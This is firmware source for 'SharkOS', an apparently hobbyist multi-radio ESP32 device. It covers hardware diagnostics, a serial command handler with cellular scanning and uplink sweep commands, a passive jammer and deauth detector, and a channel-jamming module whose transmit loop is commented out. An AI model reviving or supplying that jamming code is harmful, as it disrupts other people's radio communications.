  bool apExpected = (WiFi.getMode() == WIFI_MODE_AP || WiFi.getMode() == WIFI_MODE_APSTA);
  bool apAlive = (WiFi.softAPIP() != IPAddress(0, 0, 0, 0));
  Serial.printf("[HWDiag][WiFi] Found %d Wi-Fi network(s) | SoftAP %s (%s)\n",
                count,
                !apExpected ? "OFF(BLE-locked)" : (apAlive ? "alive=YES" : "alive=NO"),
                WiFi.softAPIP().toString().c_str());

  g_hwDiag.wifi_scan_ok = (count > 0) && (!apExpected || apAlive);
  g_hwDiag.wifi_count   = count;
  return g_hwDiag.wifi_scan_ok;
}

// Cached LLCC68 hardware oscillator/regulator/switch profile discovered at runtime
static bool  g_loraProfileValid = false;
static float g_loraTcxoV        = 0.0f;
static bool  g_loraUseLdo       = false;
static bool  g_loraDio2RfSw     = true;
static float g_loraBaseFreq     = 915.0f;

static int8_t g_loraTxPower     = -9;

static void prepareHspiForLora() {
  cc1101_driver_1.SpiStrobe(CC1101_SIDLE);
  cc1101_driver_2.SpiStrobe(CC1101_SIDLE);
  digitalWrite(CC1101_2_CS, HIGH);
  digitalWrite(PN532SS_PIN, HIGH);
  digitalWrite(CSN1_PIN, HIGH);
  lora.setRfSwitchPins(L_RXEN, L_TXEN);
  delay(5);
}

// Initialize LLCC68 using the discovered hardware profile (or sensible defaults)
int16_t loraSmartBegin(float freqMhz) {
  prepareHspiForLora();
  float f = (freqMhz > 150.0f) ? freqMhz : g_loraBaseFreq;
  int16_t st = lora.begin(f, 125.0, 7, 5, RADIOLIB_SX126X_SYNC_WORD_PUBLIC, g_loraTxPower, 8, g_loraTcxoV, g_loraUseLdo);
  if (st == RADIOLIB_ERR_NONE) {
    lora.setDio2AsRfSwitch(g_loraDio2RfSw);
  }
  return st;
}

static uint8_t loraReadStatusByte() {
  uint8_t cmd[2] = { RADIOLIB_SX126X_CMD_GET_STATUS, 0x00 };
  uint8_t rx[2]  = { 0, 0 };
  digitalWrite(LORA_NSS, LOW);
  rx[0] = cc1101_spi2.transfer(cmd[0]);
  rx[1] = cc1101_spi2.transfer(cmd[1]);
  digitalWrite(LORA_NSS, HIGH);
  delayMicroseconds(1000);
  return rx[1];
}

static uint16_t loraReadDevErrors() {
  uint8_t data[2] = {0, 0};
  lora_module.SPIreadStream(RADIOLIB_SX126X_CMD_GET_DEVICE_ERRORS, data, 2);
  return ((uint16_t)data[0] << 8) | data[1];
}

static void loraClearDevErrors() {
  const uint8_t data[2] = {0, 0};
  lora_module.SPIwriteStream(RADIOLIB_SX126X_CMD_CLEAR_DEVICE_ERRORS, data, 2);
}

// Attempt a single LLCC68 TX_DONE cycle with explicit oscillator/regulator/RF-switch/power settings
static bool tryLoraTxConfig(float freqMhz, float tcxoV, bool useLdo, bool dio2Sw, int8_t txPwr,
                            int16_t &outBeginSt, uint16_t &outDevErr, uint32_t &outIrq) {
  prepareHspiForLora();
  outIrq = 0;
  outDevErr = 0;
  // Use SF7/BW125/CR4_5 + PUBLIC sync (0x3444, distinct from POR default 0x1424!) + fast ~41ms ToA
  outBeginSt = lora.begin(freqMhz, 125.0, 7, 5, RADIOLIB_SX126X_SYNC_WORD_PUBLIC, txPwr, 8, tcxoV, useLdo);
  if (outBeginSt != RADIOLIB_ERR_NONE) {
    outDevErr = loraReadDevErrors();
    return false;
  }
  lora.setDio2AsRfSwitch(dio2Sw);
  loraClearDevErrors();

  // Check RX RSSI before TX so we know whether synthesizer/LNA works prior to PA ramp
  lora.startReceive();
  delay(15);
  int preRxRssi = (int)lora.getRSSI(false);
  uint8_t rxStat = loraReadStatusByte();
  lora.standby();

  lora.clearIrqFlags(RADIOLIB_SX126X_IRQ_ALL);
  uint32_t preIrq = lora.getIrqFlags();
  byte payload[] = { 'S','H','A','R','K','_','L','O','R','A' };
  int16_t txSt = lora.startTransmit(payload, sizeof(payload));
  uint8_t txStatImmediate = loraReadStatusByte();
  bool txDone = false;
  if (txSt == RADIOLIB_ERR_NONE && preIrq != 0xFFFF && preIrq != 0xFFFFFFFF) {
    // 10B @ SF7/BW125/CR4_5 takes ~41 ms on air; wait 80 ms then check IRQ & status
    delay(80);
    for (int p = 0; p < 12; p++) {
      outIrq = lora.getIrqFlags();
      if (outIrq != 0xFFFF && outIrq != 0xFFFFFFFF && outIrq != 0xE2E2 &&
          (outIrq & RADIOLIB_SX126X_IRQ_TX_DONE)) {
        txDone = true;
        break;
      }
      if ((outIrq != 0xE2E2) && (outIrq & RADIOLIB_SX126X_IRQ_TIMEOUT)) break;
      delay(25);
    }
    outDevErr = loraReadDevErrors();
  } else {
    outDevErr = loraReadDevErrors();
  }
  uint8_t postStat = loraReadStatusByte();
  uint8_t syncMsb = 0;
  lora_module.SPIreadRegisterBurst(0x0740, 1, &syncMsb); // 0x34 if alive, 0x14 if POR brownout!
  lora.finishTransmit();

  Serial.printf("[HWDiag][LoRa] f=%.0f pwr=%ddBm tcxo=%.1f ldo=%d dio2=%d -> preRx=%ddBm(st=0x%02X) txSt=0x%02X->0x%02X irq=0x%04lX err=0x%04X sync=0x%02X txDone=%s\n",
                freqMhz, (int)txPwr, tcxoV, (int)useLdo, (int)dio2Sw,
                preRxRssi, rxStat, txStatImmediate, postStat,
                (unsigned long)outIrq, outDevErr, syncMsb, txDone ? "YES" : "NO");
  return txDone;
}

// ── Test 4: LoRa (LLCC68) Real TX + RX RSSI + HSPI Coexistence ───────────
bool hwDiagTestLora() {
  Serial.println("[HWDiag] === 4. LoRa (LLCC68) Real TX & RX RSSI ===");
  diagBlinkYellowStep();

  prepareHspiForLora();
  pinMode(LORA_BUSY, INPUT);
  Serial.printf("[HWDiag][LoRa] Pin pre-check: NSS=%d RST=%d BUSY=%d TXEN=%d RXEN=%d\n",
                LORA_NSS, LORA_RESET, digitalRead(LORA_BUSY), L_TXEN, L_RXEN);

  struct LoraCandidate { float freq; float tcxo; bool ldo; bool dio2; int8_t pwr; };
  const LoraCandidate candidates[] = {
    { 915.0f, 0.0f, true,  true,  -9 }, // Low-current PA (-9 dBm) + XTAL + LDO (915 MHz)
    { 433.0f, 0.0f, true,  true,  -9 }, // Low-current PA (-9 dBm) + XTAL + LDO (433 MHz)
    { 915.0f, 0.0f, false, true,  -9 }, // Low-current PA (-9 dBm) + XTAL + DC-DC
    { 915.0f, 1.8f, false, true,  -9 }, // Low-current PA (-9 dBm) + TCXO 1.8V
    { 915.0f, 2.4f, true,  false, -9 }, // Low-current PA (-9 dBm) + TCXO 2.4V
    { 915.0f, 3.3f, true,  true,  -9 }, // Low-current PA (-9 dBm) + TCXO 3.3V
  };

  bool ok = false;
  int rssi = -128;
  int16_t beginSt = -2;
  uint16_t devErr = 0;
  uint32_t irq = 0;

  if (g_loraProfileValid) {
    if (tryLoraTxConfig(g_loraBaseFreq, g_loraTcxoV, g_loraUseLdo, g_loraDio2RfSw, g_loraTxPower, beginSt, devErr, irq)) {
      ok = true;
    } else {
      g_loraProfileValid = false;
    }
  }

  for (size_t i = 0; !ok && i < sizeof(candidates) / sizeof(candidates[0]); i++) {
    diagBlinkYellowStep();
    const auto &c = candidates[i];
    if (tryLoraTxConfig(c.freq, c.tcxo, c.ldo, c.dio2, c.pwr, beginSt, devErr, irq)) {
      g_loraProfileValid = true;
      g_loraBaseFreq     = c.freq;
      g_loraTcxoV        = c.tcxo;
      g_loraUseLdo       = c.ldo;
      g_loraDio2RfSw     = c.dio2;
      g_loraTxPower      = c.pwr;
      ok = true;
      break;
    }
    if (i >= 2 && beginSt == RADIOLIB_ERR_CHIP_NOT_FOUND) break;
  }

  if (ok) {
    lora.startReceive();
    delay(20);
    rssi = (int)lora.getRSSI(false);
    bool rssiSane = (rssi >= -135 && rssi <= -15);
    Serial.printf("[HWDiag][LoRa] RX ambient RSSI=%d dBm (sane=%s)\n", rssi, rssiSane ? "YES" : "NO");
    ok = rssiSane;
  } else {
    uint8_t verBuf[16] = {0};
    lora_module.SPIreadRegisterBurst(0x0320, 16, verBuf);
    Serial.print("[HWDiag][LoRa] REG 0x0320 hex: ");
    for (int k = 0; k < 16; k++) Serial.printf("%02X ", verBuf[k]);
    Serial.printf("| devErr=0x%04X busy=%d\n", loraReadDevErrors(), digitalRead(LORA_BUSY));
  }
  lora.standby();
  digitalWrite(LORA_NSS, HIGH);
  delay(5);

  // Verify CC1101 #2 still responds on shared HSPI bus
  byte v2 = cc1101_driver_2.SpiReadStatus(0x31);
  Serial.printf("[HWDiag][LoRa] Post-LoRa CC1101 #2 VER=0x%02X (%s)\n",
                v2, (v2 != 0x00 && v2 != 0xFF) ? "OK" : "FAIL");

  radioOk_lora = ok;
  g_hwDiag.lora_ok   = ok;
  g_hwDiag.lora_rssi = rssi;
  return ok;
}

// ── Test 5: NFC (PN532) Live FW + SAMConfig + Passive Poll ───────────────
bool hwDiagTestNfc() {
  Serial.println("[HWDiag] === 5. NFC (PN532) Live Probe & Passive Poll ===");
  diagBlinkYellowStep();

  // Deassert FSPI peers before talking to PN532
  digitalWrite(CC1101_1_CS, HIGH);
  digitalWrite(CSN1_PIN, HIGH);
  delay(5);

  uint32_t fw = nfc.getFirmwareVersion();
  bool ok = (fw != 0);
  bool tagFound = false;
  if (ok) {
    Serial.printf("[HWDiag][NFC] PN532 FW=0x%08X — running 150ms passive poll...\n", fw);
    nfc.SAMConfig();
    uint8_t uid[7];
    uint8_t uidLen = 0;
    tagFound = nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &uidLen, 150);
    if (tagFound) {
      String uidStr;
      for (uint8_t i = 0; i < uidLen; i++) {
        if (uid[i] < 0x10) uidStr += "0";
        uidStr += String(uid[i], HEX);
      }
      Serial.printf("[HWDiag][NFC] Tag detected! UID=%s\n", uidStr.c_str());
    } else {
      Serial.println("[HWDiag][NFC] RF poll OK (no tag held near antenna)");
    }
  } else {
    Serial.println("[HWDiag][NFC] PN532 not responding");
  }
  digitalWrite(PN532SS_PIN, HIGH);
  delay(5);

  // Verify CC1101 #1 still responds on shared FSPI bus
  byte v1 = cc1101_driver_1.SpiReadStatus(0x31);
  Serial.printf("[HWDiag][NFC] Post-NFC CC1101 #1 VER=0x%02X (%s)\n",
                v1, (v1 != 0x00 && v1 != 0xFF) ? "OK" : "FAIL");

  radioOk_nfc = ok;
  g_hwDiag.nfc_ok  = ok;
  g_hwDiag.nfc_fw  = fw;
  g_hwDiag.nfc_tag = tagFound;
  return ok;
}

// ── Test 6: IR Real NEC Transmit + RX Check ──────────────────────────────
bool hwDiagTestIr() {
  Serial.println("[HWDiag] === 6. IR TX/RX Hardware Check ===");
  diagBlinkYellowStep();

  IrReceiver.resume();
  IrSender.sendNEC(0x00, 0x42, 0);
  delay(40);

  bool loopback = false;
  if (IrReceiver.decode()) {
    Serial.printf("[HWDiag][IR] Optical loopback received! proto=%d cmd=0x%X\n",
                  (int)IrReceiver.decodedIRData.protocol,
                  (unsigned)IrReceiver.decodedIRData.command);
    loopback = true;
    IrReceiver.resume();
  } else {
    Serial.printf("[HWDiag][IR] NEC TX sent on GPIO%d (no optical loopback on GPIO%d, rx_idle=%d)\n",
                  irsenderpin, irrecivepin, digitalRead(irrecivepin));
  }

  g_hwDiag.ir_ok       = radioOk_ir;
  g_hwDiag.ir_loopback = loopback;
  return g_hwDiag.ir_ok;
}

// ── Test 7: nRF24 Optional Probe (+ RPD Sweep if Attached) ───────────────
bool hwDiagTestNrf24() {
  Serial.println("[HWDiag] === 7. nRF24 (Optional) Probe ===");
  diagBlinkYellowStep();

  digitalWrite(CC1101_1_CS, HIGH);
  digitalWrite(PN532SS_PIN, HIGH);
  deactivateNRF2();
  delay(2);

  bool present = radio1.begin() && radio1.isChipConnected();
  int busyCh = 0;
  if (present) {
    radio1.setAutoAck(false);
    radio1.startListening();
    for (uint8_t ch = 0; ch < 126; ch++) {
      radio1.setChannel(ch);
      delayMicroseconds(130);
      if (radio1.testRPD()) busyCh++;
    }
    radio1.stopListening();
    radio1.powerDown();
    Serial.printf("[HWDiag][nRF24] #1 Connected — RPD sweep active channels: %d/126\n", busyCh);
  } else {
    Serial.println("[HWDiag][nRF24] #1 Not connected (optional)");
  }
  deactivateNRF1();

  bool present2 = radio2.begin() && radio2.isChipConnected();
  if (present2) {
    radio2.powerDown();
    Serial.println("[HWDiag][nRF24] #2 Connected (CE=40 CSN=41)");
    if (!nrf2Tx) nrf2Tx = new NRF24Transceiver(&radio2);
  } else {
    Serial.println("[HWDiag][nRF24] #2 Not connected (optional, CE=40 CSN=41)");
  }
  deactivateNRF2();
  radioOk_nrf24_2 = present2;

  byte cc1Ver = cc1101_driver_1.SpiReadStatus(0x31);
  Serial.printf("[HWDiag][nRF24] Post-probe CC1101 #1 VER=0x%02X (%s)\n", cc1Ver, cc1Ver == 0x14 ? "OK" : "FAIL");

  radioOk_nrf24 = present;
  g_hwDiag.nrf24_present = present;
  g_hwDiag.nrf24_busy_ch = busyCh;
  return present;
}

// ── Test 8: ADC / Oscilloscope Real Analog Read ──────────────────────────
bool hwDiagTestAdc() {
  Serial.println("[HWDiag] === 8. ADC (Oscilloscope) Read ===");
  diagBlinkYellowStep();

  long sum = 0;
  int mn = 4096, mx = -1;
  for (int i = 0; i < 16; i++) {
    int v = analogRead(ANALOG_PIN);
    sum += v;
    if (v < mn) mn = v;
    if (v > mx) mx = v;
    delay(2);
  }
  int avg = (int)(sum / 16);
  Serial.printf("[HWDiag][ADC] GPIO%d raw: avg=%d min=%d max=%d\n", ANALOG_PIN, avg, mn, mx);

  g_hwDiag.adc_ok  = (avg >= 0 && avg <= 4095);
  g_hwDiag.adc_avg = avg;
  return g_hwDiag.adc_ok;
}

// Build compact JSON (< 480 bytes — fits in single BLE 512-MTU notification)
String hwDiagBuildJson() {
  bool corePass = g_hwDiag.cc1101_1to2 &&
                  g_hwDiag.cc1101_2to1 &&
                  g_hwDiag.ble_scan_ok &&
                  g_hwDiag.ble_emu_ok  &&
                  g_hwDiag.wifi_scan_ok;

  JsonDocument doc;
  doc["boot_diag"]   = true;
  doc["overall"]     = corePass ? "pass" : "fail";
  doc["cc1101_1to2"] = g_hwDiag.cc1101_1to2 ? "pass" : "fail";
  doc["cc1101_2to1"] = g_hwDiag.cc1101_2to1 ? "pass" : "fail";
  doc["rssi_12"]     = g_hwDiag.cc1101_rssi_12;
  doc["rssi_21"]     = g_hwDiag.cc1101_rssi_21;
  doc["cc_mod"]      = g_hwDiag.cc1101_mod;
  doc["ble_scan"]    = g_hwDiag.ble_scan_ok ? "pass" : "fail";
  doc["ble_cnt"]     = g_hwDiag.ble_count;
  doc["ble_emu"]     = g_hwDiag.ble_emu_ok ? "pass" : "fail";
  doc["wifi_scan"]   = g_hwDiag.wifi_scan_ok ? "pass" : "fail";
  doc["wifi_cnt"]    = g_hwDiag.wifi_count;
  doc["lora"]        = g_hwDiag.lora_ok ? "pass" : "nc";
  doc["lora_rssi"]   = g_hwDiag.lora_rssi;
  doc["nfc"]         = g_hwDiag.nfc_ok ? "pass" : "nc";
  doc["ir"]          = g_hwDiag.ir_ok ? (g_hwDiag.ir_loopback ? "loopback" : "tx_ok") : "fail";
  doc["nrf24"]       = g_hwDiag.nrf24_present ? "pass" : "nc";
  doc["adc"]         = g_hwDiag.adc_avg;

  String out;
  serializeJson(doc, out);
  return out;
}

// Run the complete real-world diagnostic suite, cache JSON, and emit HWDIAG_JSON
String hwDiagRunAll(bool isBoot) {
  g_bootDiagRunning = isBoot;
  Serial.println("[HWDiag] ========== REAL-WORLD HARDWARE DIAG START ==========");

  hwDiagTestCc1101();
  hwDiagTestLora();
  hwDiagTestNfc();
  hwDiagTestNrf24();
  hwDiagTestIr();
  hwDiagTestAdc();
  hwDiagTestWifi();
  hwDiagTestBle();

  // Final quick SPI check on CC1101 #1 & #2 after all shared-bus tests
  byte v1 = cc1101_driver_1.SpiReadStatus(0x31);
  byte v2 = cc1101_driver_2.SpiReadStatus(0x31);
  Serial.printf("[HWDiag] Post-suite SPI check: CC1101#1=0x%02X CC1101#2=0x%02X\n", v1, v2);

  g_bootDiagJson = hwDiagBuildJson();
  g_bootDiagRunning = false;
  g_bootDiagDone = true;
  if (isBoot) {
    g_bootDiagPendingAck = true; // flash yellow until paired!
  }

  Serial.println("[HWDiag] ========== REAL-WORLD HARDWARE DIAG END ==========");
  Serial.print("HWDIAG_JSON:");
  Serial.println(g_bootDiagJson);
  return g_bootDiagJson;
}

// Handle PC serial diagnostic commands (called from loop() when Serial has input)
void hwDiagHandleSerialCommand(const String &rawLine) {
  String cmd = rawLine;
  cmd.trim();
  if (cmd.length() == 0) return;

  Serial.printf("[SerialCLI] rx: %s\n", cmd.c_str());

  if (cmd == "diag.run") {
    hwDiagRunAll(false);
    return;
  }
  if (cmd == "diag.json" || cmd == "diag.get") {
    if (g_bootDiagJson.length() == 0) g_bootDiagJson = hwDiagBuildJson();
    Serial.print("HWDIAG_JSON:");
    Serial.println(g_bootDiagJson);
    return;
  }
  if (cmd == "diag.cc1101") {
    hwDiagTestCc1101();
    Serial.print("HWDIAG_JSON:");
    Serial.println(hwDiagBuildJson());
    return;
  }
  if (cmd == "diag.ble") {
    hwDiagTestBle();
    Serial.print("HWDIAG_JSON:");
    Serial.println(hwDiagBuildJson());
    return;
  }
  if (cmd == "diag.wifi") {
    hwDiagTestWifi();
    Serial.print("HWDIAG_JSON:");
    Serial.println(hwDiagBuildJson());
    return;
  }
  if (cmd == "diag.lora") {
    hwDiagTestLora();
    Serial.print("HWDIAG_JSON:");
    Serial.println(hwDiagBuildJson());
    return;
  }
  if (cmd == "diag.nfc") {
    hwDiagTestNfc();
    Serial.print("HWDIAG_JSON:");
    Serial.println(hwDiagBuildJson());
    return;
  }
  if (cmd == "diag.ir") {
    hwDiagTestIr();
    Serial.print("HWDIAG_JSON:");
    Serial.println(hwDiagBuildJson());
    return;
  }
  if (cmd == "diag.nrf24") {
    hwDiagTestNrf24();
    Serial.print("HWDIAG_JSON:");
    Serial.println(hwDiagBuildJson());
    return;
  }
  if (cmd == "diag.adc") {
    hwDiagTestAdc();
    Serial.print("HWDIAG_JSON:");
    Serial.println(hwDiagBuildJson());
    return;
  }
  if (cmd == "sdr.selftest") {
    sdr_run_selftest();
    return;
  }
  if (cmd == "sdr.xtal") {
    Serial.println(sdr_xtal_json());
    return;
  }
  if (cmd.startsWith("sdr.lock ")) {
    float mhz = cmd.substring(9).toFloat();
    String err;
    if (!sdr_lock_start(mhz, 15, err)) {
      Serial.printf("{\"cell_lock\":{\"started\":false,\"error\":\"%s\"}}\n", err.c_str());
    } else {
      Serial.printf("{\"cell_lock\":{\"started\":true,\"mhz\":%.1f}}\n", mhz);
    }
    return;
  }
  if (cmd == "sdr.status") {
    Serial.println(sdr_scan_status_json());
    return;
  }
  if (cmd == "sdr.stop") {
    sdr_scan_stop();
    Serial.println("{\"cell_scan\":{\"stopping\":true}}");
    return;
  }
  if (cmd == "txp.get") {
    Serial.println(tx_power_get_json());
    return;
  }
  if (cmd.startsWith("txp.set ")) {
    int sp = cmd.indexOf(' ', 8);
    if (sp < 0) { Serial.println("{\"tx_power_error\":\"usage_txp.set_<radio>_<val>\"}"); return; }
    String radio = cmd.substring(8, sp);
    int val = cmd.substring(sp + 1).toInt();
    String err, resp;
    if (!tx_power_set(radio, val, err, resp)) {
      Serial.printf("{\"tx_power_error\":\"%s\"}\n", err.c_str());
    } else {
      Serial.println(resp);
    }
    return;
  }
  if (cmd == "sdr.uplink" || cmd.startsWith("sdr.uplink ")) {
    int band = 30;
    if (cmd.startsWith("sdr.uplink ")) {
      int b = cmd.substring(11).toInt();
      if (b > 0) band = b;
    }
    String err;
    if (!sdr_uplink_start(band, err)) {
      Serial.printf("{\"uplink_sweep\":{\"started\":false,\"error\":\"%s\"}}\n", err.c_str());
    } else {
      Serial.printf("{\"uplink_sweep\":{\"started\":true,\"band\":%d}}\n", band);
    }
    return;
  }
  if (cmd == "sdr.spectrum" || cmd.startsWith("sdr.spectrum ")) {
    uint32_t f_start = 2400, f_stop = 2484, step = 4;
    if (cmd.startsWith("sdr.spectrum ")) {
      sscanf(cmd.c_str() + 13, "%lu %lu %lu", (unsigned long *)&f_start, (unsigned long *)&f_stop, (unsigned long *)&step);
    }
    String err;
    if (!sdr_spectrum_start(f_start, f_stop, step, err)) {
      Serial.printf("{\"spectrum_summary\":{\"started\":false,\"error\":\"%s\"}}\n", err.c_str());
    } else {
      Serial.printf("{\"spectrum_summary\":{\"started\":true,\"lo\":%lu,\"hi\":%lu,\"step\":%lu}}\n",
                    (unsigned long)f_start, (unsigned long)f_stop, (unsigned long)step);
    }
    return;
  }
  if (cmd == "sdr.scan" || cmd.startsWith("sdr.scan ")) {
    String scope = "all";
    int bands[12] = {0};
    int numBands = 0;
    if (cmd.startsWith("sdr.scan ")) {
      int b = cmd.substring(9).toInt();
      if (b > 0) {
        scope = "single";
        bands[0] = b;
        numBands = 1;
      }
    }
    String err;
    if (!sdr_scan_start(scope, bands, numBands, 30, false, 0, err)) {
      Serial.printf("{\"cell_scan\":{\"started\":false,\"error\":\"%s\"}}\n", err.c_str());
    } else {
      Serial.printf("{\"cell_scan\":{\"started\":true,\"scope\":\"%s\"}}\n", scope.c_str());
    }
    return;
  }

  // Forward any standard SharkOS BLE/Wi-Fi command to the normal event queue
  events_enqueue_command(cmd);
}

#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\jammer-spec-channel.ino"
#include "globals.h"
// Config
int nrfspesChannel = 40;
int nrfspesPaLevelIndex = 3;     // MAX
int nrfspesDataRateIndex = 2;    // 2MBPS
unsigned long nrfspesJamDuration = 1000;

int nrfspesSelectedMenu = 0;

const char* menuLabels[] = {"Channel", "PA Level", "Data Rate", "attack"};
const int menuCount = 4;


#ifndef NO_OLED
static const unsigned char image_bluetooth_not_connected_bits[] U8X8_PROGMEM = {0x40,0x00,0xc1,0x00,0x42,0x01,0x44,0x02,0x48,0x04,0x10,0x04,0x20,0x02,0x40,0x00,0xa0,0x00,0x50,0x01,0x48,0x02,0x44,0x04,0x40,0x0a,0x40,0x11,0x80,0x20,0x00,0x00};
static const unsigned char image_wifi_not_connected_bits[] U8X8_PROGMEM = {0x84,0x0f,0x00,0x68,0x30,0x00,0x10,0xc0,0x00,0xa4,0x0f,0x01,0x42,0x30,0x02,0x91,0x40,0x04,0x08,0x85,0x00,0xc4,0x1a,0x01,0x20,0x24,0x00,0x10,0x4a,0x00,0x80,0x15,0x00,0x40,0x20,0x00,0x00,0x42,0x00,0x00,0x85,0x00,0x00,0x02,0x01,0x00,0x00,0x00};
#endif


    





void updateRadios() {
  rf24_pa_dbm_e paLevels[] = {RF24_PA_MIN, RF24_PA_LOW, RF24_PA_HIGH, RF24_PA_MAX};
  rf24_datarate_e rates[] = {RF24_250KBPS, RF24_1MBPS, RF24_2MBPS};

  radio1.setPALevel(paLevels[nrfspesPaLevelIndex]);
  radio1.setDataRate(rates[nrfspesDataRateIndex]);
}

void jamChannelNow(int channel) {
  byte d1[32], d2[32];
  for (int i = 0; i < 32; i++) {
    d1[i] = random(0, 256);
    d2[i] = random(0, 256);
  }



char chanStr[5];
char freqStr[10];



  // while (!isPressed(BTN_BACK)) {
  //   radio1.setChannel(channel);
  //   radio1.stopListening();
  //   radio1.write(d1, sizeof(d1));

  //   radio2.setChannel(channel);
  //   radio2.stopListening();
  //   radio2.write(d2, sizeof(d2));
  //   delayMicroseconds(100);
  // }

  
}





void jammspecchannel() {

  // if (isPressed(BTN_UP)) {
  //   nrfspesSelectedMenu = (nrfspesSelectedMenu - 1 + menuCount) % menuCount;
  //   delay(200);
  // }

  // if (isPressed(BTN_DOWN)) {
  //   nrfspesSelectedMenu = (nrfspesSelectedMenu + 1) % menuCount;
  //   delay(200);
  // }

  // if (isPressed(BTN_LEFT)) {
  //   if (nrfspesSelectedMenu == 0) nrfspesChannel = max(nrfspesChannel - 1, 0);
  //   if (nrfspesSelectedMenu == 1) nrfspesPaLevelIndex = max(nrfspesPaLevelIndex - 1, 0);
  //   if (nrfspesSelectedMenu == 2) nrfspesDataRateIndex = max(nrfspesDataRateIndex - 1, 0);
  //   updateRadios();
  //   delay(150);
  // }

  // if (isPressed(BTN_RIGHT)) {
  //   if (nrfspesSelectedMenu == 0) nrfspesChannel = min(nrfspesChannel + 1, 125);
  //   if (nrfspesSelectedMenu == 1) nrfspesPaLevelIndex = min(nrfspesPaLevelIndex + 1, 3);
  //   if (nrfspesSelectedMenu == 2) nrfspesDataRateIndex = min(nrfspesDataRateIndex + 1, 2);
  //   updateRadios();
  //   delay(150);
  // }

  // if (isPressed(BTN_SELECT) && nrfspesSelectedMenu == 3) {
  //   drawjammspeschannelMenu();
  //   jamChannelNow(nrfspesChannel);
 
  // }
}


#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\jammer_detect.ino"
// ─────────────────────────────────────────────────────────────────────────
// All-Band RF Jammer & Frequency-Sweep Detector (jammer_detect.ino)
//
// Passive RF spectrum & interference monitor across EVERY SharkOS
// radio and frequency band:
//   1. Sub-GHz 315 MHz ISM (303.8–345.0 MHz, CC1101)
//   2. Sub-GHz 433 MHz ISM (390.0–462.6 MHz, CC1101)
//   3. Sub-GHz 868/915 MHz ISM (868.0–927.5 MHz, CC1101)
//   4. LoRa CSS 868/915 MHz (LLCC68 ambient RSSI across 4 channels)
//   5. Wi-Fi 2.4 GHz (2412–2472 MHz, Ch 1–13 congestion + Deauth flood counter)
//   6. BLE 2.4 GHz (2402/2426/2480 MHz adv flood / spam density)
//   7. nRF24 2.4 GHz raw carrier sweep (2400–2525 MHz, 126 x 1 MHz RPD bins)
//   8. NFC 13.56 MHz external RF field (PN532) + IR 38 kHz optical saturation
//
// Distinguishes:
//   - "clear"    : normal noise floor or brief legitimate packet bursts (<40% duty)
//   - "targeted" : continuous high-duty carrier/noise pinned to 1–2 frequencies
//   - "sweep"    : broadband barrage (>=3 bins simultaneously hot) OR a sweeping
//                  jammer hopping across >=3 distinct frequencies over recent passes
// ─────────────────────────────────────────────────────────────────────────

#include "globals.h"
#include <ArduinoJson.h>
#include <SPI.h>
#include <WiFi.h>

extern ELECHOUSE_CC1101 cc1101_driver_1;
extern ELECHOUSE_CC1101 cc1101_driver_2;
extern LLCC68 lora;
extern Adafruit_PN532 nfc;
extern RF24 radio1;
extern bool radioOk_cc1101_1;
extern bool radioOk_cc1101_2;
extern bool radioOk_lora;
extern bool radioOk_nfc;
extern bool radioOk_nrf24;

// Updated passively by Wi-Fi promiscuous callback when active
volatile uint32_t g_wifiDeauthCount = 0;
volatile uint32_t g_wifiMgmtBurst   = 0;

static const int JAM_SUBGHZ_BINS = 16;
static const float kJamSubGhzMhz[JAM_SUBGHZ_BINS] = {
  // 315 MHz band (0..4)
  303.87f, 310.00f, 315.00f, 318.00f, 345.00f,
  // 433 MHz band (5..10)
  390.00f, 418.00f, 433.05f, 433.92f, 434.78f, 462.56f,
  // 868 / 915 MHz band (11..15)
  868.00f, 868.35f, 902.50f, 915.00f, 927.50f
};

static int8_t  g_jamBaseSub[JAM_SUBGHZ_BINS] = {0};
static bool    g_jamCalibrated = false;

// Rolling 6-pass history of peak hot bin index (-1 if none) to catch sweeping jammers
static const int JAM_HIST_LEN = 6;
static int8_t  g_jamHotBinHist[JAM_HIST_LEN] = {-1, -1, -1, -1, -1, -1};
static uint8_t g_jamHistPos = 0;
static uint8_t g_jamTargetedStreak = 0;
static unsigned long g_jamFirstSeenMs = 0;

static int jamRawToDbm(byte raw) {
  return (raw >= 128) ? ((int)raw - 256) / 2 - 74 : (int)raw / 2 - 74;
}

static void jamPrepCc1101Rx(ELECHOUSE_CC1101 &drv) {
  digitalWrite(PN532SS_PIN, HIGH);
  digitalWrite(CSN1_PIN, HIGH);
  digitalWrite(LORA_NSS, HIGH);
  drv.SpiStrobe(CC1101_SIDLE);
  drv.RegConfigSettings();
  drv.setCCMode(0);
  drv.setModulation(2);   // Wide OOK/ASK envelope energy detector
  drv.setRxBW(325.0f);    // 325 kHz RX filter bandwidth catches wide & slightly offset jammers
  drv.SpiWriteReg(CC1101_MCSM0, 0x18); // FS_AUTOCAL on IDLE->RX
}

static int jamReadCc1101BinDbm(ELECHOUSE_CC1101 &drv, float mhz) {
  drv.SpiStrobe(CC1101_SIDLE);
  drv.setMHZ(mhz);
  drv.SpiStrobe(CC1101_SRX);
  delayMicroseconds(1350);
  int dbm = jamRawToDbm(drv.SpiReadStatus(CC1101_RSSI));
  drv.SpiStrobe(CC1101_SIDLE);
  return dbm;
}

// Check PN532 hardware external 13.56 MHz RF field detector (GetGeneralStatus 0x04)
static bool jamCheckNfcExternalField() {
  if (!radioOk_nfc) return false;
  digitalWrite(CC1101_1_CS, HIGH);
  digitalWrite(CSN1_PIN, HIGH);
  // Turn off our own RF field first so any detected field is external
  uint8_t rfOff[] = { 0x32, 0x01, 0x00 };
  nfc.sendCommandCheckAck(rfOff, sizeof(rfOff), 18);
  uint8_t getStat[] = { 0x04 }; // PN532_COMMAND_GETGENERALSTATUS
  if (!nfc.sendCommandCheckAck(getStat, sizeof(getStat), 18)) {
    digitalWrite(PN532SS_PIN, HIGH);
    return false;
  }
  delayMicroseconds(800);
  uint8_t rx[12] = {0};
  SPI.beginTransaction(SPISettings(1000000, LSBFIRST, SPI_MODE0));
  digitalWrite(PN532SS_PIN, LOW);
  delayMicroseconds(50);
  SPI.transfer(0x03); // PN532_SPI_DATAREAD
  for (int i = 0; i < 11; i++) rx[i] = SPI.transfer(0x00);
  digitalWrite(PN532SS_PIN, HIGH);
  SPI.endTransaction();
  // Frame: [00 00 FF len lcs D5 05 err Field nbTg ...] -> rx[8] is External Field (0 or 1)
  return (rx[5] == 0xD5 && rx[6] == 0x05 && rx[8] == 0x01);
}

